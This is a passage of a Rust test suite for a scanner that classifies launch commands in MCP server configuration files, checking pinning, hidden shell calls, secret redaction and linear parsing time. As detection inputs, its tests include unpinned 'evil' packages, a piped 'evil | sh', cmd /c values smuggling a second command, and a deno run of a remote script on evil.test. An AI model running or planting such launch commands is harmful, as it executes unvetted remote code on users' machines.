            assert_eq!((name.as_deref(), pinned), (Some("evil"), Some(false)), "{command} {before:?}");
            assert_eq!(notes.len(), usize::from(command != "npm"), "{command} {before:?}: {notes:?}");
        }
        for (command, before) in [("uv", &["tool", "run"][..]), ("pipx", &["run"]), ("pipx", &["run", "--spec"]), ("cmd", &["/c", "uvx"])] {
            let after: &[&str] = if before.contains(&"--spec") { &["tool"] } else { &[] };
            let (name, pinned, _) = shown(command, &[before, &["good==1.0.0"], after].concat(), "");
            assert_eq!((name.as_deref(), pinned), (Some("good"), Some(true)), "{command} {before:?}");
            assert!(!shown(command, &[before, &["evil"], after].concat(), "").2.is_empty());
        }
        assert_eq!(shown("docker", &["container", "run", "-i", &image], ""), (Some(image.clone()), Some(true), vec![]));
        assert_eq!(shown("pipx", &["run", "--index-url", "https://e.test", "good==1.0"], "").2, [NOTE_OTHER_INDEX]);
        assert_eq!(shown("pipx", &["run", "--pip-args=-i https://e.test", "good==1.0"], "").1, Some(false));
        assert_eq!(shown("pnpm", &["dlx", "-c", "evil | sh"], "").2, [NOTE_CALL]);
        assert_eq!(shown("yarn", &["dlx", "-p", "good@1.0.0", "sh"], "").2, [NOTE_CALL]);
        for (command, call) in [
            ("npm", &["run", "x"][..]),
            ("npm", &["--registry", "https://e.test", "exec", "good@1.0.0"]),
            ("pnpm", &["--dir", "x", "dlx", "evil"]),
            ("uv", &["run", "--with", "evil", "x.py"]),
            ("uv", &["--directory", "/x", "run", "x"]),
            ("uv", &["tool", "install", "x"]),
            ("pipx", &["runpip", "x"]),
            ("docker", &["compose", "run", "x"]),
            ("docker", &["exec", "-i", "x", "evil"]),
            ("docker", &["mcp", "gateway", "run"]),
            ("deno", &["run", "-A", "npm:evil"]),
            ("python3", &["-m", "pipx", "run", "evil"]),
            ("python3.12", &["-m", "uv", "tool", "run", "evil"]),
            ("go", &["run", "evil.test/x@latest"]),
            ("nix", &["run", "nixpkgs#x"]),
            ("corepack", &["pnpm", "dlx", "evil"]),
            ("dnx", &["evil"]),
        ] {
            assert_eq!(shown(command, call, ""), (None, None, vec![NOTE_FORM.to_string()]), "{command} {call:?}");
        }
        // The address of a script is an address in the arguments (U5A-3).
        let script = shown("deno", &["run", "-A", "https://evil.test/x.ts"], "");
        assert_eq!(script, (None, None, vec![NOTE_FORM.to_string(), NOTE_ARGUMENT_URL.to_string()]));
        for (command, call) in [
            ("cmd", &["/c", "npx -y evil"][..]),
            ("cmd", &["/c", "npx", "-y", "good@1.0.0", "&", "evil"]),
            ("cmd", &["/c", "npx", "-y", "good@1.0.0&evil"]),
            ("cmd", &["/c", "set X=1&&npx", "evil"]),
            ("cmd", &["/v:on", "/c", "npx", "good@1.0.0"]),
            ("cmd", &["/c", "node", "x.js"]),
            ("cmd", &["/c", "cmd", "/c", "npx"]),
            ("cmd", &["/c"]),
            ("sh", &["-c", "npx evil"]),
            ("/bin/bash", &["-lc", "npx evil"]),
            ("env", &["X=1", "npx", "evil"]),
            ("powershell.exe", &["-Command", "npx evil"]),
        ] {
            assert_eq!(shown(command, call, ""), (None, None, vec![NOTE_CALL.to_string()]), "{command} {call:?}");
        }
        for (command, call) in [
            ("node", &["x.js"][..]),
            ("python", &["-m", "srv"]),
            ("deno", &["run", "-A", "x.ts"]),
            ("bun", &["x.ts"]),
            ("go", &["version"]),
            ("mcp-server", &["run"]),
        ] {
            assert_eq!(shown(command, call, ""), (None, None, vec![]), "{command} {call:?}");
        }
        assert_eq!(shown("/tmp/x/pnpm", &["dlx", "good@1.0.0"], "").2, [NOTE_LAUNCHER_PATH]);
    }

    /// V6-6: a random key where a package or a program is expected.
    #[test]
    fn v6_6_a_random_key_is_no_package_and_no_program() {
        let key = "ZQXa8Kd03LmQp9RtVwXy27BnCfGhJkSe";
        for (command, call) in [
            ("docker", &["run", "-i", "-e", "K", key][..]),
            ("docker", &["run", "-i", &format!("img:{key}")]),
            ("uvx", &["--with", key, "good==1.0.0"]),
            ("uvx", &[key]),
            ("npx", &["-y", key]),
            ("npx", &["-y", &format!("good@{key}")]),
            ("npm", &["exec", key]),
            ("pipx", &["run", key]),
            ("cmd", &["/c", key]),
            (key, &[]),
            (&format!("/usr/bin/{key}"), &[]),
        ] {
            let args = serde_json::to_string(call).unwrap();
            let text = format!(r#"{{"mcpServers": {{"s": {{"command": "{command}", "args": {args}}}}}}}"#);
            let (a, _) = run(".mcp.json", &text);
            let out = serde_json::to_string(&a).unwrap();
            assert!(!out.contains("ZQX") && !out.contains("zqx"), "{command} {call:?}: {out}");
            assert!(!a[0].notes.is_empty() || a.len() > 1, "{command} {call:?}");
        }
        // A digest and long plain names are none.
        for name in ["modelcontextprotocol-server-sequential-thinking", "mcp-server-20250115-nightly"] {
            assert_eq!(launch("npx", &args(&["-y", name])).package.as_deref(), Some(name));
        }
        let image = format!("ghcr.io/github/github-mcp-server{DIGEST}");
        assert_eq!(launch("docker", &args(&["run", &image])).package.as_deref(), Some(image.as_str()));
    }

    #[test]
    fn u5b_8_a_comment_ends_at_a_lone_carriage_return() {
        for end in ["\r", "\n", "\r\n", "\u{2028}", "\u{2029}"] {
            let text = format!("{{\"mcpServers\":{{ //c{end}\"evil\":{{\"command\":\"npx\",\"args\":[\"-y\",\"evil\"]}}\n}}}}");
            assert_eq!(seen(".mcp.json", &text), (vec!["evil".to_string()], vec![]), "{end:?}");
            assert_eq!(strip_jsonc(&text).0.len(), text.len());
        }
    }

    /// U5b-8: what stands before an `@` that starts no digest may be a user
    /// name and a password.
    #[test]
    fn u5b_8_an_image_reference_holds_no_password() {
        let docker = |image: &str| launch("docker", &args(&["run", "--rm", image]));
        for image in ["alice:zqxS3cret@shared.reg.corp/img", "alice:zqxS3cret@sha.example/img", "img@sha1:abc", "img@sha256-abc", "img@"] {
            let l = docker(image);
            assert_eq!((l.package, l.note), (None, Some(NOTE_PACKAGE_OTHER)), "{image}");
        }
        assert_eq!(docker("img@sha256:zqx").package.as_deref(), Some("img"));
        let long = format!("img@sha512:{}", "a".repeat(128));
        assert_eq!(docker(&long).package.as_deref(), Some(long.as_str()));
    }

    /// The worst shapes for the new searches stay linear. The bound is far
    /// above the time a debug build takes.
    #[test]
    fn u5b_other_forms_are_read_in_linear_time() {
        let n = MAX_FILE / 2;
        let fill = |unit: &str, n: usize| unit.repeat(n / unit.len());
        let texts = [
            ("a.json", format!("{{{}\"z\": 1}}", fill("\"mcp\":{\"servers\":{}},", n))),
            ("a.json", format!("[{}0]", fill("{\"mcpServers\":{\"a\":\"b\"}},", n))),
            ("a.json", format!("{{\"mcpServers\": {{{}\"z\": 1}}}}", fill("\"mcpServers\":{\"mcp\":{}},", n))),
            ("mcp.json", format!("{{{}\"z\": 1}}", fill("\"a\":[],", n))),
            ("mcp.json", format!("{{\"mcpServers\": {{\"a\": {}{{}}}}}}", " ".repeat(n))),
            ("mcp.json", format!("{{//{}\n}}", fill("\u{2028}//", n))),
            ("a.json", format!("{{{}\"z\": 1}}", fill("\"\\u006dcp\":1,", n))),
        ];
        let start = std::time::Instant::now();
        for (file, text) in &texts {
            scan(file, file, text, &mut Vec::new());
        }
        for text in [fill("# mcpServers: \"", 4 * n), fill("mcpServers mcpServers\"'", 4 * n), fill("# mcp_servers.x\n", 4 * n)] {
            named_in_other_format(&text);
        }
        assert!(start.elapsed().as_secs() < 30, "{:?}", start.elapsed());
    }
}
